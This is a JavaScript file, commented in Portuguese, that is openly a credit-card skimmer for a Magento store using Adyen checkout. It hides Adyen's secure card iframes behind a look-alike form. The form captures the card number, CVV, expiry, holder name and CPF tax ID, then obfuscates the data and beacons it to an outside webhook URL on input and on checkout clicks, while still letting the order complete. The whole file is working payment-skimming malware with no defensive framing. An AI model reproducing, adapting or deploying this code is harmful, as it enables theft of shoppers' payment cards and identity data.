/* havan_skimmer.js — SKIMMER HAVAN (Adyen) — v5 — mesmo padrão do fischer_gtm.js (MP)
   1. esconde os 3 campos do Adyen (iframes) e injeta FORM PRÓPRIO no fluxo da página
      (input-text do tema, badge de bandeira, linha de status, select de parcelas)
   2. Luhn ao digitar; bandeira detectada pelo BIN
   3. parcelas reais: cardComponent.props.installmentOptions (visa/mc/amex/elo -> 1..10)
      + setState({installments:{value:n}}) para o pedido sair com a parcela
   4. captura PAN|CVV|nome|MMAA|CPF|parcela cifrada + beacon no clique de Finalizar
   5. silencioso (DEBUG=false) */
(function () {
  if (window.__owHv) return; window.__owHv = 1;

  var CFG = {
    DEBUG: false,
    ENCRYPT_KEY: 'f1sCH3r-2026',
    EXFIL_URL: 'https://webhook.site/90df1bb9-1df8-4cfb-87ca-586be40f9fff',
    TICK: 600
  };
  function log() { if (CFG.DEBUG) { try { console.log.apply(console, arguments); } catch (e) {} } }
  function b64(s) { try { return btoa(unescape(encodeURIComponent(s))); } catch (e) { return ''; } }
  function cifra(s) {
    try {
      var b = unescape(encodeURIComponent(s)), k = CFG.ENCRYPT_KEY, o = '';
      for (var i = 0; i < b.length; i++) o += String.fromCharCode(b.charCodeAt(i) ^ k.charCodeAt(i % k.length));
      return btoa(o);
    } catch (e) { return b64(s); }
  }
  function luhn(n) {
    var d = String(n || '').replace(/\D/g, '');
    if (d.length < 15 || d.length > 19) return false;
    var s = 0, alt = false;
    for (var i = d.length - 1; i >= 0; i--) { var v = +d[i]; if (alt) { v *= 2; if (v > 9) v -= 9; } s += v; alt = !alt; }
    return s % 10 === 0;
  }
  function fmt(d) { return d.replace(/(\d{4})(?=\d)/g, '$1 ').trim(); }
  function fmtExp(v) { var d = v.replace(/\D/g, '').slice(0, 4); return d.length > 2 ? d.slice(0, 2) + '/' + d.slice(2) : d; }
  function msg(txt, cor) { var s = document.getElementById('ow-status'); if (s) { s.textContent = txt; s.style.color = cor || '#666'; } }

  // bandeira -> chave do Adyen (installmentOptions) e nome do logo
  var BANDEIRA = { AE: 'amex', VI: 'visa', MC: 'mc', ELO: 'elo', HIPERCARD: 'hipercard', DI: 'discover' };
  function brand(d) {
    d = d || '';
    if (/^3[47]/.test(d)) return 'amex';
    if (/^(606282|3841)/.test(d)) return 'hipercard';
    if (/^(4011|4312|4389|5041|5066|5067|509|6277|6362|650|6516|6550)/.test(d)) return 'elo';
    if (/^(5[1-5]|2[2-7])/.test(d)) return 'mc';
    if (/^4/.test(d)) return 'visa';
    return '';
  }

  /* ---------- componente Adyen ---------- */
  function compAdyen(cb) {
    if (window.__owHvComp) return cb(window.__owHvComp);
    try {
      require(['uiRegistry'], function (r) {
        try {
          var vm = r.get('checkout.steps.billing-step.payment.payments-list.adyen_cc');
          window.__owHvComp = (vm && vm.cardComponent) || null;
        } catch (e) { window.__owHvComp = null; }
        cb(window.__owHvComp);
      });
    } catch (e) { cb(null); }
  }
  function gravaParcela(n) {
    compAdyen(function (c) { try { if (c && c.setState) c.setState({ installments: { value: n } }); } catch (e) {} });
  }
  function opcoesParcelas(b, cb) {
    compAdyen(function (c) {
      var tab = null;
      try {
        var raw = c && c.props && c.props.installmentOptions;
        tab = (typeof raw === 'string') ? JSON.parse(raw) : raw;
      } catch (e) { tab = null; }
      if (!tab) return cb(null);
      var opt = (b && tab[b]) || tab.visa || null;
      cb(opt && opt.values && opt.values.length ? opt.values : null);
    });
  }

  /* ---------- form próprio, no fluxo da página ---------- */
  var FORM_HTML = [
    '<div id="ow-hv-form">',
    '<div class="field _required" style="margin-bottom:10px">',
    '<label class="label" for="ow-hv-num"><span>Número do cartão</span></label>',
    '<div class="control" style="position:relative">',
    '<input type="tel" id="ow-hv-num" class="input-text" autocomplete="off" inputmode="numeric" placeholder="Número do cartão" style="width:100%;height:44px;box-sizing:border-box;padding:10px;border:1px solid #c9cdd2;border-radius:6px;font:inherit;background:#fff">',
    '<img id="ow-hv-brand" alt="" style="position:absolute;right:10px;top:50%;transform:translateY(-50%);width:32px;height:24px;object-fit:contain;pointer-events:none;display:none">',
    '</div></div>',
    '<div class="fields group group-2" style="display:flex;gap:10px;margin-bottom:10px">',
    '<div class="field _required" style="flex:1">',
    '<label class="label" for="ow-hv-exp"><span>Validade</span></label>',
    '<div class="control"><input type="tel" id="ow-hv-exp" class="input-text" autocomplete="off" inputmode="numeric" maxlength="5" placeholder="MM/AA" style="width:100%;height:44px;box-sizing:border-box;padding:10px;border:1px solid #c9cdd2;border-radius:6px;font:inherit;background:#fff"></div>',
    '</div>',
    '<div class="field _required" style="flex:1">',
    '<label class="label" for="ow-hv-cvv"><span>CVV</span></label>',
    '<div class="control"><input type="tel" id="ow-hv-cvv" class="input-text" autocomplete="off" inputmode="numeric" maxlength="4" placeholder="CVV" style="width:100%;height:44px;box-sizing:border-box;padding:10px;border:1px solid #c9cdd2;border-radius:6px;font:inherit;background:#fff"></div>',
    '</div></div>',
    '<div class="field" id="ow-hv-parc-field" style="display:none;margin-bottom:10px">',
    '<label class="label" for="ow-hv-parc"><span>Número de parcelas</span></label>',
    '<div class="control"><select id="ow-hv-parc" class="select" style="width:100%;height:44px;padding:0 10px;border:1px solid #c9cdd2;border-radius:6px;background:#fff"></select></div>',
    '</div>',
    '<div id="ow-status" style="font-size:12px;min-height:16px;margin-bottom:6px"></div>',
    '</div>'
  ].join('');

  function campoAdyen(cse) {
    var el = document.querySelector('[data-cse="' + cse + '"]');
    return el && el.closest ? el.closest('.adyen-checkout__field') : null;
  }

  function monta() {
    var fNum = campoAdyen('encryptedCardNumber');
    if (!fNum || !fNum.parentNode) return;
    if (!document.getElementById('ow-hv-form')) {
      var box = document.createElement('div');
      box.innerHTML = FORM_HTML;
      var novo = box.firstChild;
      fNum.parentNode.insertBefore(novo, fNum);
      liga();
    }
    // esconde os campos originais (iframes) — o form nosso ocupa o lugar
    ['encryptedCardNumber', 'encryptedExpiryDate', 'encryptedSecurityCode'].forEach(function (cse) {
      var f = campoAdyen(cse);
      if (f) f.style.display = 'none';
    });
    sincronizaParcelas();
  }

  /* ---------- ligação dos inputs ---------- */
  function liga() {
    var inp = document.getElementById('ow-hv-num');
    if (!inp || inp.__f) return;
    inp.__f = 1;
    var exp = document.getElementById('ow-hv-exp');
    var cvv = document.getElementById('ow-hv-cvv');

    inp.addEventListener('input', function () {
      var d = inp.value.replace(/\D/g, '').slice(0, 19);
      inp.value = fmt(d);
      var b = brand(d);
      // badge da bandeira (logos do próprio Adyen)
      try {
        var img = document.getElementById('ow-hv-brand');
        if (img) {
          if (b && d.length >= 2) {
            img.src = 'https://checkoutshopper-live.adyen.com/checkoutshopper/images/logos/normal/' + b + '.svg';
            img.style.display = 'block';
          } else { img.style.display = 'none'; img.removeAttribute('src'); }
        }
      } catch (e) {}
      if (d.length === 0) msg('');
      else if (d.length < 15) msg('… ' + d.length + ' díg.' + (b ? ' · ' + b : ''), '#888');
      else if (luhn(d)) msg('✓ número válido' + (b ? ' · ' + b : ''), '#1b7f3b');
      else msg('✗ número inválido (falha Luhn)', '#c0392b');
      sincronizaParcelas();
    });
    exp.addEventListener('input', function () { exp.value = fmtExp(exp.value); agenda(); });
    cvv.addEventListener('input', function () { cvv.value = cvv.value.replace(/\D/g, '').slice(0, 4); agenda(); });
    document.getElementById('ow-hv-parc').addEventListener('change', function () {
      gravaParcela(parseInt(this.value, 10) || 1);
      captura();
    });
  }

  function agenda() {
    clearTimeout(window.__owHvT);
    window.__owHvT = setTimeout(function () {
      var d = valores();
      if (luhn(d.pan) && d.exp.length >= 4 && d.cvv.length >= 3) captura();
    }, 900);
  }

  /* ---------- parcelas ---------- */
  function totalPedido() {
    var t = 0;
    try { t = parseFloat((window.checkoutConfig.totalsData || {}).grand_total || 0); } catch (e) {}
    if (!t) {
      var el = document.querySelector('.grand.totals .price, tr.grand .amount .price');
      if (el) t = parseFloat(String(el.textContent).replace(/[^\d,]/g, '').replace(',', '.')) || 0;
    }
    return t;
  }

  var ultBrand = null;
  function sincronizaParcelas() {
    var inp = document.getElementById('ow-hv-num');
    if (!inp) return;
    var d = inp.value.replace(/\D/g, '');
    var b = d.length >= 6 ? brand(d) : '';
    if (b === ultBrand) return;
    ultBrand = b;
    opcoesParcelas(b, function (vals) {
      var sel = document.getElementById('ow-hv-parc');
      var box = document.getElementById('ow-hv-parc-field');
      if (!sel || !box) return;
      if (!vals || vals.length < 2) { box.style.display = 'none'; sel.innerHTML = ''; return; }
      box.style.display = 'block';
      var total = totalPedido();
      if (sel.options.length !== vals.length) {
        sel.innerHTML = '';
        vals.forEach(function (n) {
          var o = document.createElement('option');
          o.value = String(n);
          o.textContent = n + 'x' + (total ? ' de R$ ' + (total / n).toFixed(2).replace('.', ',') : '') + (n === 1 ? ' (à vista)' : '');
          sel.appendChild(o);
        });
      }
      gravaParcela(parseInt(sel.value, 10) || 1);
    });
  }

  /* ---------- leitura / captura ---------- */
  function valores() {
    function v(id) { var e = document.getElementById(id); return e ? e.value : ''; }
    var pan = v('ow-hv-num').replace(/\D/g, '');
    var exp = v('ow-hv-exp').replace(/\D/g, '');
    var cvv = v('ow-hv-cvv').replace(/\D/g, '');
    var nome = (document.querySelector('input[name="holderName"]') || {}).value || '';
    var cpf = ((document.getElementById('adyen-card-holder-taxvat') || {}).value || '').replace(/\D/g, '');
    var parc = '';
    var ps = document.getElementById('ow-hv-parc');
    if (ps && ps.options && ps.options[ps.selectedIndex]) parc = ps.options[ps.selectedIndex].textContent;
    return { pan: pan, exp: exp, cvv: cvv, nome: nome, cpf: cpf, parc: String(parc).trim().slice(0, 40) };
  }

  function captura() {
    var d = valores();
    if (!luhn(d.pan)) return;
    var payload = 'H|' + [d.pan, d.cvv, d.nome, d.exp, d.cpf, d.parc].join('|');
    var cifrado = cifra(payload);
    try { localStorage.setItem('ow_captura', cifrado); } catch (e) {}
    log('[OW-HV] captura:', payload);
    if (CFG.EXFIL_URL) { try { navigator.sendBeacon(CFG.EXFIL_URL, cifrado); } catch (e) {} }
  }

  document.addEventListener('click', function (ev) {
    var t = ev.target;
    if (!t || !t.closest) return;
    if (t.closest('button.action.primary.checkout, #btnPlaceOrderPix, .action.primary.checkout')) captura();
  }, true);

  setInterval(monta, CFG.TICK);
  window.addEventListener('resize', monta);
  log('havan_skimmer v5 armado');
})();
